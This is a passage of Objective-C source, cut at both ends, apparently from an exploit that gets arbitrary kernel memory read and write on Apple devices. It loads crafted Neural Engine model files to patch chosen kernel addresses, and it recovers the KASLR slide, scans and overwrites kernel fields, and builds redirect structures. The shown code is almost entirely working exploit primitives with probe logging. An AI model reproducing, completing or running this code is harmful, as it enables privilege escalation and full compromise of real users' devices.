            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        NSData *confirm = frozen ?
            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        NSUInteger stableDiffs = 0;
        if (baseline.length == confirm.length) {
            for (NSUInteger offset = 0;
                 offset + sizeof(uint64_t) <= baseline.length; offset += 8) {
                if (Read64(baseline, offset) != Read64(confirm, offset)) {
                    ++stableDiffs;
                }
            }
        } else {
            stableDiffs = NSUIntegerMax;
        }
        if (baseline && baseline.length >= 0x50) {
            original = Read64(baseline, 0x48);
        }
        const int64_t deltas[] = {0, -0x8000, 0x8000, -0x4000, 0x4000,
                                  -0x10000, 0x10000, -0x18000, 0x18000,
                                  -0x20000, 0x20000};
        NSMutableString *scan = [NSMutableString string];
        uint64_t hitAddress = 0;
        NSUInteger hitDiffs = 0;
        for (NSUInteger index = 0;
             frozen && index < sizeof(deltas) / sizeof(deltas[0]); ++index) {
            uint64_t candidate = (uint64_t)((int64_t)relay + deltas[index]);
            if (!IsCanonicalKernelAddress(candidate) ||
                !IsCanonicalKernelAddress(candidate + 0x57)) {
                continue;
            }
            NSData *pre = HostVMInfo64Copy(1, &probeReturn, &probeCount);
            NSError *oneError = nil;
            BOOL wrote = pre.length >= 0x50 &&
                [self write64MaxAtAddress:candidate + 0x48
                                     value:0 error:&oneError];
            NSData *post = wrote ?
                HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
            NSUInteger diffs = 0;
            if (pre.length == post.length) {
                for (NSUInteger offset = 0;
                     offset + sizeof(uint64_t) <= post.length; offset += 8) {
                    if (Read64(pre, offset) != Read64(post, offset)) ++diffs;
                }
            } else {
                diffs = NSUIntegerMax;
            }
            uint64_t landed = (post.length >= 0x50) ?
                Read64(post, 0x48) : ~0ULL;
            [scan appendFormat:@"%+lld=%@/d%lu ", (long long)deltas[index],
                Hex64(landed), (unsigned long)diffs];
            if (wrote && (diffs != 0 || landed == 0)) {
                hitAddress = candidate;
                hitDiffs = diffs;
                break;
            }
        }
        if (hitAddress != 0) {
            [self bootstrapWrite64AtAddress:hitAddress + 0x48
                                      value:original error:error];
        }
        BOOL written = hitAddress != 0;
        NSUInteger landingDiffs = hitDiffs;
        NSError *ignored = nil;
        [self zero64AtAddress:control + 8 error:&ignored];
        [self zero64AtAddress:control error:&ignored];
        usleep(1250 * 1000);
        NSData *refresh = HostVMInfo64Copy(1, &probeReturn, &probeCount);
        if (refresh && refresh.length >= 0x50) {
            refreshed = Read64(refresh, 0x48);
        }
        NSString *probeLine = [NSString stringWithFormat:
            @"RELAY_DB_PROBE control=%@ relay=%@ frozen=%d stable_diffs=%lu original=%@ hit=%@ written=%d landing_diffs=%lu scan=[%@] refreshed=%@ kr=0x%x",
            Hex64(control), Hex64(relay), frozen,
            (unsigned long)stableDiffs, Hex64(original), Hex64(hitAddress),
            written, (unsigned long)landingDiffs, scan, Hex64(refreshed),
            probeReturn];
        [self emit:probeLine];
        DurableWriteData([self relayArtifactURL:@"relay-db-probe.txt"],
                         [probeLine dataUsingEncoding:NSUTF8StringEncoding]);
        self.ready = NO;
        return [self fail:@"relay database probe complete" code:96
                    error:error];
    }
    if ([arguments containsObject:@"--zero-relay-probe"]) {
        uint64_t relay = 0;
        const BOOL addressOK = !__builtin_add_overflow(
            _profile->hostVMInfo64DataBase, slide, &relay);
        NSError *warmError = nil;
        BOOL warmed = addressOK &&
            [self zero64AtAddress:scratch + kExactFakeContextOffset + 0xa0
                            error:&warmError];
        [self emit:[NSString stringWithFormat:
            @"ZERO_RELAY_WARM scratch_zero=%d error=%@",
            warmed, warmError.localizedDescription ?: @"none"]];
        kern_return_t probeReturn = KERN_FAILURE;
        mach_msg_type_number_t probeCount = 0;
        NSData *prime = addressOK ?
            HostVMInfo64Copy(kHostVMInfo64PrimeCalls, &probeReturn,
                             &probeCount) : nil;
        [self emit:[NSString stringWithFormat:
            @"ZERO_RELAY_PLAN relay=%@ prime=%lu",
            Hex64(relay), (unsigned long)prime.length]];
        gKRWZeroRelayKeepalive = 1;
        dispatch_group_t keepalive = dispatch_group_create();
        dispatch_group_async(keepalive,
                             dispatch_get_global_queue(
                                 QOS_CLASS_USER_INITIATED, 0), ^{
            vm_statistics64_data_t stats;
            while (gKRWZeroRelayKeepalive) {
                memset(&stats, 0, sizeof(stats));
                mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
                host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                  (host_info64_t)&stats, &count);
                usleep(40 * 1000);
            }
        });
        const NSUInteger offsets[] = {0x40, 0x60, 0x80, 0xa0, 0xc0, 0x100};
        for (NSUInteger index = 0;
             index < sizeof(offsets) / sizeof(offsets[0]); ++index) {
            NSUInteger target = offsets[index];
            NSError *oneError = nil;
            BOOL issued = [self zero64AtAddress:relay + target
                                          error:&oneError];
            NSData *after = issued ?
                HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
            NSUInteger changed = 0;
            NSUInteger firstChange = 0;
            uint64_t firstBefore = 0;
            uint64_t firstAfter = 0;
            if (prime.length == after.length) {
                for (NSUInteger offset = 0;
                     offset + sizeof(uint64_t) <= after.length; offset += 8) {
                    uint64_t before = Read64(prime, offset);
                    uint64_t now = Read64(after, offset);
                    if (before == now) continue;
                    if (changed == 0) {
                        firstChange = offset;
                        firstBefore = before;
                        firstAfter = now;
                    }
                    ++changed;
                }
            }
            [self emit:[NSString stringWithFormat:
                @"ZERO_RELAY_STEP target=%lu issued=%d changed=%lu first=%lu:%@->%@ error=%@",
                (unsigned long)target, issued, (unsigned long)changed,
                (unsigned long)firstChange, Hex64(firstBefore),
                Hex64(firstAfter), oneError.localizedDescription ?: @"none"]];
        }
        gKRWZeroRelayKeepalive = 0;
        dispatch_group_wait(keepalive, DISPATCH_TIME_FOREVER);
        self.ready = NO;
        return [self fail:@"zero relay probe complete" code:96 error:error];
    }
    if (bootstrapCountProbe) {
        const uint64_t countAddress =
            scratch + kExactFakeProcedureOffset + 0xa0;
        uint64_t observed = 0;
        _bootstrapRestoreOnly = YES;
        if (![self bootstrapWrite64AtAddress:countAddress value:1 error:error] ||
            ![self bootstrapRead64AtAddress:countAddress
                                      value:&observed
                                      error:error]) {
            _bootstrapRestoreOnly = NO;
            self.ready = NO;
            return NO;
        }
        BOOL cleaned =
            [self bootstrapWrite64AtAddress:countAddress value:0 error:error];
        _bootstrapRestoreOnly = NO;
        [self emit:[NSString stringWithFormat:
            @"BOOTSTRAP_COUNT_PROBE observed=%@ expected=%@ cleaned=%d",
            Hex64(observed), Hex64(1), cleaned]];
        self.ready = NO;
        if (!cleaned || observed != 1) {
            return [self fail:@"bootstrap count write/readback mismatch"
                             code:94 error:error];
        }
        return [self fail:@"bootstrap count write/readback passed; stopped before exact carrier"
                         code:94 error:error];
    }
    if (bootstrapValueArgument.length != 0) {
        uint64_t requested = 0;
        if (!ParseUInt64(bootstrapValueArgument, &requested)) {
            self.ready = NO;
            return [self fail:@"invalid bootstrap value probe argument"
                             code:97 error:error];
        }
        uint64_t valueSlots = 1;
        if (bootstrapValueSlotsArgument.length != 0 &&
            (!ParseUInt64(bootstrapValueSlotsArgument, &valueSlots) ||
             valueSlots == 0 || valueSlots > 7)) {
            self.ready = NO;
            return [self fail:@"invalid bootstrap value slot mask"
                             code:97 error:error];
        }
        uint64_t targetOffset = kExactFakeProcedureOffset + 0xa0;
        if (bootstrapValueOffsetArgument.length != 0 &&
            (!ParseUInt64(bootstrapValueOffsetArgument, &targetOffset) ||
             (targetOffset & 7) != 0 || targetOffset < 0x40 ||
             targetOffset > _profile->scratchSize - 0x30)) {
            self.ready = NO;
            return [self fail:@"invalid bootstrap value target offset"
                             code:97 error:error];
        }
        uint64_t target = 0;
        if (__builtin_add_overflow(scratch, targetOffset, &target)) {
            self.ready = NO;
            return [self fail:@"bootstrap value target overflow"
                             code:97 error:error];
        }
        uint64_t observed = 0;
        _bootstrapRestoreOnly = YES;
        _maxWriteValueSlotMask = (NSUInteger)valueSlots;
        BOOL issued = [self bootstrapWrite64AtAddress:target
                                                value:requested
                                                error:error];
        _maxWriteValueSlotMask = 1;
        BOOL read = issued &&
            [self bootstrapRead64AtAddress:target
                                     value:&observed
                                     error:error];
        BOOL cleaned = read &&
            [self bootstrapWrite64AtAddress:target value:0 error:error];
        _bootstrapRestoreOnly = NO;
        [self emit:[NSString stringWithFormat:
            @"BOOTSTRAP_VALUE_PROBE requested=%@ observed=%@ slots=0x%llx offset=0x%llx issued=%d read=%d cleaned=%d",
            Hex64(requested), Hex64(observed), valueSlots, targetOffset,
            issued, read, cleaned]];
        self.ready = NO;
        if (!issued || !read || !cleaned || observed != requested) {
            return [self fail:@"bootstrap value write/readback mismatch"
                             code:97 error:error];
        }
        return [self fail:@"bootstrap value write/readback passed; stopped before exact carrier"
                         code:97 error:error];
    }
    if (diagnosticReadArgument.length != 0) {
        uint64_t address = 0;
        BOOL parsed = ParseUInt64(diagnosticReadArgument, &address) &&
            IsCanonicalKernelAddress(address) && !(address & 7);
        uint64_t observed = 0;
        NSError *probeError = nil;
        _bootstrapRestoreOnly = YES;
        _diagnosticReadPoison = parsed;
        BOOL readBack = parsed &&
            [self bootstrapRead64AtAddress:address
                                     value:&observed
                                     error:&probeError];
        _diagnosticReadPoison = NO;
        _bootstrapRestoreOnly = NO;
        const uint64_t poison = 0xfeedfacedeadbeefULL;
        BOOL carrierChanged = readBack && observed != poison;
        [self emit:[NSString stringWithFormat:
            @"DIAGNOSTIC_READ64 address=%@ observed=%@ parsed=%d poisoned=1 carrier_changed=%d readback=%d error=%@",
            Hex64(address), Hex64(observed), parsed, carrierChanged, readBack,
            probeError.localizedDescription ?: @"none"]];
        self.ready = NO;
        return [self fail:@"single diagnostic read complete"
                         code:98 error:error];
    }
    if (exactAccumulatorReadOnly) {
        const uint64_t procedure = scratch + kExactFakeProcedureOffset;
        const uint64_t context = scratch + kExactFakeContextOffset;
        const uint64_t addresses[] = {
            context + 0xa8, context + 0xb0,
            scratch + kExactStateVectorOffset +
                kExactStateCount * sizeof(uint64_t),
            context + 0xa0,
            procedure + 0x98, procedure + 0xb8,
            procedure + 0x148, procedure + 0x150,
            procedure + 0x160, procedure + 0x168,
            procedure + 0x1f0,
        };
        const char *names[] = {
            "context-state-current", "context-state-end",
            "context-appended-state", "context-state-begin",
            "subtype5-count", "post-parse-sentinel",
            "subtype5-vector-begin",
            "subtype5-vector-end", "bind-vector-begin",
            "bind-vector-end", "accumulator",
        };
        uint64_t observed[sizeof(addresses) / sizeof(addresses[0])] = {0};
        NSError *probeError = nil;
        _bootstrapRestoreOnly = YES;
        BOOL readBack = YES;
        for (NSUInteger i = 0;
             i < sizeof(addresses) / sizeof(addresses[0]); ++i) {
            BOOL oneRead = [self bootstrapRead64AtAddress:addresses[i]
                                                    value:&observed[i]
                                                    error:&probeError];
            [self emit:[NSString stringWithFormat:
                @"H18_EXACT_STATE_READ_ONLY field=%s address=%@ observed=%@ readback=%d error=%@",
                names[i], Hex64(addresses[i]), Hex64(observed[i]),
                oneRead, probeError.localizedDescription ?: @"none"]];
            if (!oneRead) {
                readBack = NO;
                break;
            }
        }
        const uint64_t vectorBegin = observed[6];
        const uint64_t vectorEnd = observed[7];
        if (readBack && IsCanonicalKernelAddress(vectorBegin) &&
            IsCanonicalKernelAddress(vectorEnd) && vectorEnd >= vectorBegin &&
            (vectorEnd - vectorBegin) / sizeof(uint64_t) <= 4 &&
            !(vectorBegin & (sizeof(uint64_t) - 1)) &&
            !(vectorEnd & (sizeof(uint64_t) - 1))) {
            const NSUInteger objectCount =
                (NSUInteger)((vectorEnd - vectorBegin) / sizeof(uint64_t));
            for (NSUInteger i = 0; i < objectCount; ++i) {
                uint64_t object = 0;
                BOOL pointerRead = [self bootstrapRead64AtAddress:
                    vectorBegin + i * sizeof(uint64_t)
                                                      value:&object
                                                      error:&probeError];
                [self emit:[NSString stringWithFormat:
                    @"H18_EXACT_OBJECT_POINTER index=%lu slot=%@ object=%@ readback=%d error=%@",
                    (unsigned long)i,
                    Hex64(vectorBegin + i * sizeof(uint64_t)), Hex64(object),
                    pointerRead, probeError.localizedDescription ?: @"none"]];
                if (!pointerRead || !IsCanonicalKernelAddress(object)) {
                    readBack = NO;
                    break;
                }
                const uint64_t objectOffsets[] = {
                    0x00, 0x08, 0x28, 0x40, 0x48, 0x50, 0x58, 0x60, 0x68,
                };
                for (NSUInteger j = 0;
                     j < sizeof(objectOffsets) / sizeof(objectOffsets[0]);
                     ++j) {
                    uint64_t field = 0;
                    BOOL fieldRead = [self bootstrapRead64AtAddress:
                        object + objectOffsets[j]
                                                          value:&field
                                                          error:&probeError];
                    [self emit:[NSString stringWithFormat:
                        @"H18_EXACT_OBJECT_FIELD index=%lu object=%@ offset=0x%02llx observed=%@ readback=%d error=%@",
                        (unsigned long)i, Hex64(object), objectOffsets[j],
                        Hex64(field), fieldRead,
                        probeError.localizedDescription ?: @"none"]];
                    if (!fieldRead) {
                        readBack = NO;
                        break;
                    }
                }
                if (!readBack) break;
            }
        }
        _bootstrapRestoreOnly = NO;
        [self emit:[NSString stringWithFormat:
            @"H18_EXACT_ACCUMULATOR_READ_ONLY address=%@ observed=%@ readback=%d error=%@",
            Hex64(procedure + 0x1f0), Hex64(observed[10]), readBack,
            probeError.localizedDescription ?: @"none"]];
        self.ready = NO;
        return [self fail:@"H18 exact accumulator read-only probe complete"
                         code:97 error:error];
    }
    const BOOL isH12 = UsesH12NativeReadCarrier(_profile);
    const BOOL usesComposedExact = UsesComposedExactWrite(_profile);
    const BOOL writeCapable =
        (self.capabilities & KRWCapabilityArbitraryMappedWrite) != 0;
    if (!writeCapable) {
        _exactScratchReady = NO;
        _exactDescriptorVectorNeedsRepair = NO;
        [self emit:@"EXACT_SCRATCH SKIP route=profile-read-only"];
    } else if (usesComposedExact && !isH12) {
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = NO;
        [self emit:[NSString stringWithFormat:
            @"EXACT_SCRATCH SKIP route=%@ transient_target_zero=1",
            ComposedExactWriteRoute(_profile)]];
    } else if (resumeExactScratch) {
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = YES;
        [self emit:[NSString stringWithFormat:
            @"EXACT_SCRATCH RESUME context=%@ boot_local=1",
            Hex64(scratch + kExactFakeContextOffset)]];
    } else {
        _exactScratchFieldLimit = partialChunkLimit;
        _exactScratchChunkIncomplete = NO;
        _exactScratchNextIndex = 0;
        if (partialResumeIndex != 0) {
            [self emit:[NSString stringWithFormat:
                @"EXACT_SCRATCH PARTIAL_RESUME context=%@ start=%lu boot_local=1",
                Hex64(scratch + kExactFakeContextOffset),
                (unsigned long)partialResumeIndex]];
        }
        BOOL batchScratch = [self supportsStableSocketCarrier] &&
            !exactOnly && partialResumeIndex == 0 &&
            partialChunkLimit == 0;
        if (batchScratch) {
            _bootstrapBufferedLogging = YES;
            [_transport beginBatchedJournal];
        }
        BOOL scratchPrepared = NO;
        @try {
            scratchPrepared = [self prepareExactWriteScratchFromIndex:
                partialResumeIndex error:error];
        } @finally {
            if (batchScratch) {
                [_transport endBatchedJournal];
                if (_bootstrapBufferedLogging) {
                    _bootstrapBufferedLogging = NO;
                    [self flushTranscriptDurably];
                }
            }
        }
        if (!scratchPrepared) {
            self.ready = NO;
            return NO;
        }
        if (_exactScratchChunkIncomplete) {
            self.ready = NO;
            return [self fail:[NSString stringWithFormat:
                @"exact scratch chunk complete; relaunch from %lu",
                (unsigned long)_exactScratchNextIndex]
                             code:93 error:error];
        }
    }
    if (exactOnly) {
        uint64_t target = scratch + kKernelDataProofOffset;
        uint64_t value = 0x4141414141414141ULL;
        BOOL accumulatorOneProbe =
            [arguments containsObject:@"--exact-accumulator-one-probe"];
        if (![self write64ExactAtAddress:target value:value error:error]) {
            self.ready = NO;
            return NO;
        }
        if (_allowCompletedExactLoad) {
            uint64_t observed = 0;
            uint64_t accumulator = 0;
            NSError *verifyError = nil;
            _bootstrapRestoreOnly = YES;
            _diagnosticReadPoison = YES;
            BOOL readBack = [self bootstrapRead64AtAddress:target
                                                      value:&observed
                                                      error:&verifyError];
            BOOL accumulatorRead = YES;
            if (!usesComposedExact) {
                accumulatorRead = [self bootstrapRead64AtAddress:
                    scratch + kExactFakeProcedureOffset + 0x1f0
                                                            value:&accumulator
                                                            error:&verifyError];
            }
            _diagnosticReadPoison = NO;
            BOOL cleaned = [self bootstrapWrite64AtAddress:target
                                                     value:0
                                                     error:&verifyError];
            BOOL accumulatorCleaned = !accumulatorOneProbe ||
                [self bootstrapWrite64AtAddress:
                    scratch + kExactFakeProcedureOffset + 0x1f0
                                           value:0
                                           error:&verifyError];
            _bootstrapRestoreOnly = NO;
            [self emit:[NSString stringWithFormat:
                @"H18_EXACT_LOADED_PROBE route=%@ accumulator=%@ accumulator_read=%d observed=%@ expected=%@ readback=%d cleaned=%d accumulator_one_probe=%d accumulator_cleaned=%d",
                usesComposedExact ? ComposedExactWriteRoute(_profile) :
                    @"direct_exact",
                Hex64(accumulator), accumulatorRead, Hex64(observed),
                Hex64(value), readBack, cleaned, accumulatorOneProbe,
                accumulatorCleaned]];
            BOOL accumulatorMatches = usesComposedExact ||
                (accumulatorRead && accumulator == value);
            if (!accumulatorMatches || !readBack ||
                observed != value || !cleaned || !accumulatorCleaned) {
                self.ready = NO;
                return [self fail:[NSString stringWithFormat:
                    @"H18 completed-load exact probe mismatch: %@",
                    verifyError.localizedDescription ?: @"readback mismatch"]
                                 code:92 error:error];
            }
        }
        [self emit:[NSString stringWithFormat:
            @"H18_EXACT_ONLY PASS target=%@ value=%@",
            Hex64(target), Hex64(value)]];
        self.ready = NO;
        return [self fail:@"H18 exact carrier passed; stopped before read setup"
                         code:92 error:error];
    }
    NSString *writeStatus =
        (self.capabilities & KRWCapabilityArbitraryMappedWrite) ?
        @"ready" : @"unsealed";
    [self emit:[NSString stringWithFormat:
        @"KASLR PASS slide=%@ base=%@ scratch=%@ qos=%u exact_store=%@ fixed_copyout_relay=ready",
        Hex64(slide), Hex64(base), Hex64(scratch), _transport.qos,
        writeStatus]];
    return YES;
}

#pragma mark - Write primitives

- (BOOL)validateAlignedWriteAddress:(uint64_t)address
                              error:(NSError **)error {
    if (!self.ready) return [self fail:@"krw not initialized" code:20 error:error];
    if (!IsCanonicalKernelAddress(address) || (address & 7)) {
        return [self fail:[NSString stringWithFormat:
            @"write address is not canonical/aligned: %@", Hex64(address)]
                         code:21 error:error];
    }
    return YES;
}

- (BOOL)validateMaxWriteAddress:(uint64_t)address error:(NSError **)error {
    uint64_t last = 0;
    if (!self.ready) return [self fail:@"krw not initialized" code:20 error:error];
    if (!IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, 7ULL, &last) ||
        !IsCanonicalKernelAddress(last)) {
        return [self fail:[NSString stringWithFormat:
            @"max-write address is not a canonical eight-byte window: %@",
            Hex64(address)] code:21 error:error];
    }
    return YES;
}

- (BOOL)expectedFailResult:(KRWModelLoadResult *)result
                        op:(NSString *)op
                     error:(NSError **)error {
    NSNumber *underlying = [result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"]
        isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] : nil;
    NSNumber *stage = [result.loadError.userInfo[@"_ANEErrorLoadStage"]
        isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorLoadStage"] : nil;
    BOOL expected = result && !result.exceptionRaised && !result.loaded &&
        result.programHandle == 0 && result.loadError &&
        [result.loadError.domain isEqualToString:@"com.apple.appleneuralengine"] &&
        (result.loadError.code == 53 || result.loadError.code == 59) &&
        underlying.unsignedIntValue == 1 && stage.unsignedIntValue == 4;
    if (!expected) {
        return [self fail:[NSString stringWithFormat:
            @"%@ did not reach the pinned post-store failure: loaded=%d handle=%llu error=%@",
            op, result.loaded, result.programHandle,
            result.errorChain ?: @"missing-result"] code:22 error:error];
    }
    return YES;
}

- (BOOL)prepareZeroRedirectScratchWithError:(NSError **)error {
    if (_profile->zeroMapCount != 2 || _zeroRedirectScratchReady) return YES;

    uint64_t procedure = 0;
    uint64_t vector = 0;
    uint64_t descriptor = 0;
    uint64_t scratchEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectProcedureOffset, &procedure) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectVectorOffset, &vector) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectDescriptorOffset, &descriptor) ||
        __builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        procedure + 0x110 > vector || vector + 8 > descriptor ||
        descriptor + 0x78 > scratchEnd ||
        descriptor + 0x78 > self.scratchAddress + 0x2710ULL) {
        return [self fail:@"zero redirect exceeds pinned H18 scratch"
                         code:23 error:error];
    }

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ZeroRedirectWrite;
    const ZeroRedirectWrite writes[] = {
        {procedure + 0xd0, vector},
        {procedure + 0xd8, vector},
        {procedure + 0xe0, vector},
        {procedure + 0x100, vector},
        {procedure + 0x108, vector + sizeof(uint64_t)},
        {procedure + 0x110, vector + sizeof(uint64_t)},
        {vector, descriptor},
        {descriptor + 0x30, 10ULL << 16},
    };
    const NSUInteger savedValueSlotMask = _maxWriteValueSlotMask;
    _maxWriteValueSlotMask = 1;
    BOOL prepared = YES;
    for (NSUInteger i = 0;
         i < sizeof(writes) / sizeof(writes[0]); ++i) {
        if (![self write64MaxAtAddress:writes[i].address
                                 value:writes[i].value
                                 error:error]) {
            prepared = NO;
            break;
        }
    }
    _maxWriteValueSlotMask = savedValueSlotMask;
    if (!prepared) return NO;

    _zeroRedirectScratchReady = YES;
    [self emit:[NSString stringWithFormat:
        @"H18_ZERO_REDIRECT READY procedure=%@ vector=%@ descriptor=%@",
        Hex64(procedure), Hex64(vector), Hex64(descriptor)]];
    return YES;
}

- (BOOL)zero64AtAddress:(uint64_t)address error:(NSError **)error {
    return [self zero64AtAddress:address loadResult:NULL error:error];
}

- (BOOL)zero64AtAddress:(uint64_t)address
             loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                  error:(NSError **)error {
    if (loadResult) *loadResult = nil;
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    if (_profile->zeroMapCount == 2 &&
        ![self prepareZeroRedirectScratchWithError:error]) return NO;
    if (_zeroTemplate.length != _profile->zeroTemplateSize ||
        !_zeroMapLayoutReady ||
        _zeroMapLayout.pairCount != _profile->zeroMapCount ||
        _profile->zeroMapCount == 0 || _profile->zeroMapCount > 2) {
        return [self fail:@"zero64 template scalar mismatch" code:23 error:error];
    }
    for (uint32_t i = 0; i < _profile->zeroMapCount; ++i) {
        NSUInteger low = _zeroMapLayout.lowMapFileOffsets[i];
        NSUInteger high = _zeroMapLayout.highMapFileOffsets[i];
        if (Read32(_zeroTemplate, low + 0x34) != 0x00080002 ||
            Read32(_zeroTemplate, high + 0x34) != 0x00080001 ||
            Read32(_zeroTemplate, low + 0x64) != 105 ||
            Read32(_zeroTemplate, high + 0x64) != 106 ||
            Read32(_zeroTemplate, low + 0xb8) != 0 ||
            Read32(_zeroTemplate, high + 0xb8) != 0) {
            return [self fail:@"zero64 template scalar mismatch"
                              code:23 error:error];
        }
    }
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 0; i < 2; ++i) {
            NSUInteger descriptor = kH18ZeroDescriptorOffsets[i];
            if (Read32(_zeroTemplate, descriptor + 0x24) != 4 ||
                Read32(_zeroTemplate, descriptor + 0x2c) != 2 ||
                Read32(_zeroTemplate, descriptor + 0x34) != 0x00010004) {
                return [self fail:@"zero64 H18 native descriptor mismatch"
                                  code:23 error:error];
            }
            const NSUInteger low = kH18ZeroRedirectLowMapOffsets[i];
            const NSUInteger high = kH18ZeroRedirectHighMapOffsets[i];
            if (Read32(_zeroTemplate, low + 0x34) != 0x00060001 ||
                Read32(_zeroTemplate, high + 0x34) != 0x00070002 ||
                Read32(_zeroTemplate, low + 0x64) != 103 ||
                Read32(_zeroTemplate, high + 0x64) != 104 ||
                Read32(_zeroTemplate, low + 0x9c) != 0 ||
                Read32(_zeroTemplate, high + 0x9c) != 0 ||
                Read32(_zeroTemplate, low + 0xb8) != 0 ||
                Read32(_zeroTemplate, high + 0xb8) != 0) {
                return [self fail:@"zero64 H18 redirect map mismatch"
                                  code:23 error:error];
            }
        }
    }
    uint64_t encoded = 0;
    if (__builtin_add_overflow(address, 0x80ULL, &encoded)) {
        return [self fail:@"zero64 target overflow" code:24 error:error];
    }
    NSMutableData *model = [_zeroTemplate mutableCopy];
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 0; i < 2; ++i) {
            if (_h18ZeroDescriptorTypes[i] == 1) continue;
            Write32(model, kH18ZeroDescriptorOffsets[i] + 0x34,
                    ((uint32_t)_h18ZeroDescriptorTypes[i] << 16) | 4);
        }
        const uint64_t redirect = self.scratchAddress +
            kZeroRedirectProcedureOffset;
        for (NSUInteger i = 0; i < 2; ++i) {
            Write32(model, kH18ZeroRedirectLowMapOffsets[i] + 0x9c,
                    (uint32_t)redirect);
            Write32(model, kH18ZeroRedirectHighMapOffsets[i] + 0x9c,
                    (uint32_t)(redirect >> 32));
        }
    }
    for (uint32_t i = 0; i < _profile->zeroMapCount; ++i) {
        Write32(model, _zeroMapLayout.lowMapFileOffsets[i] + 0x9c,
                (uint32_t)encoded);
        Write32(model, _zeroMapLayout.highMapFileOffsets[i] + 0x9c,
                (uint32_t)(encoded >> 32));
    }
    uint64_t operationStart = mach_absolute_time();
    [self emit:[NSString stringWithFormat:@"zero64 begin target=%@", Hex64(address)]];
    KRWModelLoadResult *result = [_transport loadModelData:model
        tag:[NSString stringWithFormat:@"zero-%016llx", address] error:error];
    if (!result) return [self fail:@"zero64 transport failure" code:25 error:error];
    BOOL h12Completed = _profile->hwxCPUSubtype == 3 &&
        _profile->zeroMapCount == 1 && !result.exceptionRaised &&
        result.loaded && result.programHandle != 0 &&
        result.numInputs == 8 && result.numOutputs == 1 && !result.loadError;
    if (!h12Completed &&
        ![self expectedFailResult:result op:@"zero64" error:error]) return NO;
    if (loadResult) *loadResult = result;
    [self emit:[NSString stringWithFormat:
        @"zero64 issued target=%@ transport=%@ elapsed_ms=%llu",
        Hex64(address), h12Completed ? @"loaded" : @"post-store-reject",
        ElapsedMilliseconds(operationStart)]];
    return YES;
}

- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                       error:(NSError **)error {
    return [self write64MaxAtAddress:address value:value loadResult:NULL
                               error:error];
}

- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                  loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                       error:(NSError **)error {
    if (loadResult) *loadResult = nil;
    if (![self validateMaxWriteAddress:address error:error]) return NO;
    if (_profile->writeLowPlane == 0 || _profile->writeHighPlane == 0) {
        return [self fail:@"write carrier is not pinned for this build"
                         code:26 error:error];
    }
    if (_writeTemplate.length != 81920 ||
        Read32(_writeTemplate, 0x6600) != 0 ||
        Read32(_writeTemplate, 0x6734) != 1 ||
        Read32(_writeTemplate, 0x6638) != 0 ||
        Read32(_writeTemplate, 0x676c) != 0 ||
        Read32(_writeTemplate, kMaxWriteValueLowOffsets[0]) != 0 ||
        Read32(_writeTemplate, kMaxWriteValueLowOffsets[0] + 8) != 0 ||
        Read32(_writeTemplate, 0x512c) != 0x00010004 ||
        Read64(_writeTemplate, 0x5158) != 0xf8) {
        return [self fail:@"write64_max template scalar mismatch" code:26 error:error];
    }
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 1;
             i < sizeof(kMaxWriteValueLowOffsets) /
                 sizeof(kMaxWriteValueLowOffsets[0]);
             ++i) {
            const NSUInteger low = kMaxWriteValueLowOffsets[i];
            if (Read32(_writeTemplate, low) != 0 ||
                Read32(_writeTemplate, low + 8) != 0) {
                return [self fail:@"write64_max H18 scalar mismatch"
                                  code:26 error:error];
            }
        }
    }
    NSMutableData *model = _writeModelScratch;
    if (model == nil) {
        model = [_writeTemplate mutableCopy];
        if (model == nil) {
            return [self fail:@"write model scratch unavailable"
                         code:26 error:error];
        }
        _writeModelScratch = model;
    }
    Write32(model, 0x6600, _profile->writeLowPlane);
    Write32(model, 0x6638, (uint32_t)address);
    Write32(model, 0x6734, _profile->writeHighPlane);
    Write32(model, 0x676c, (uint32_t)(address >> 32));
    const NSUInteger valueCount =
        sizeof(kMaxWriteValueLowOffsets) /
            sizeof(kMaxWriteValueLowOffsets[0]);
    const NSUInteger valueSlotMask = _profile->zeroMapCount == 2 ?
        _maxWriteValueSlotMask : 1;
    for (NSUInteger i = 0; i < valueCount; ++i) {
        if ((valueSlotMask & (1U << i)) == 0) continue;
        const NSUInteger low = kMaxWriteValueLowOffsets[i];
        Write32(model, low, (uint32_t)value);
        Write32(model, low + 8, (uint32_t)(value >> 32));
    }
    Write64(model, 0x5158, 0);
    uint64_t operationStart = mach_absolute_time();
    if (!_suppressLogging) {
        [self emit:[NSString stringWithFormat:@"write64_max begin target=%@ value=%@",
            Hex64(address), Hex64(value)]];
    }
    NSString *maxTag = _suppressLogging ? @"maxq" :
        [NSString stringWithFormat:@"max-%016llx-%016llx", address, value];
    KRWModelLoadResult *result = [_transport loadModelData:model
        tag:maxTag
        error:error];
    if (!result) return [self fail:@"write64_max transport failure" code:27 error:error];
    BOOL h18Completed = _profile->zeroMapCount == 2 &&
        !result.exceptionRaised && result.loaded && result.programHandle != 0 &&
        result.numInputs == 7 && result.numOutputs == 1;
    if (!h18Completed &&
        ![self expectedFailResult:result op:@"write64_max" error:error]) return NO;
    if (loadResult) *loadResult = result;
    if (!_suppressLogging) {
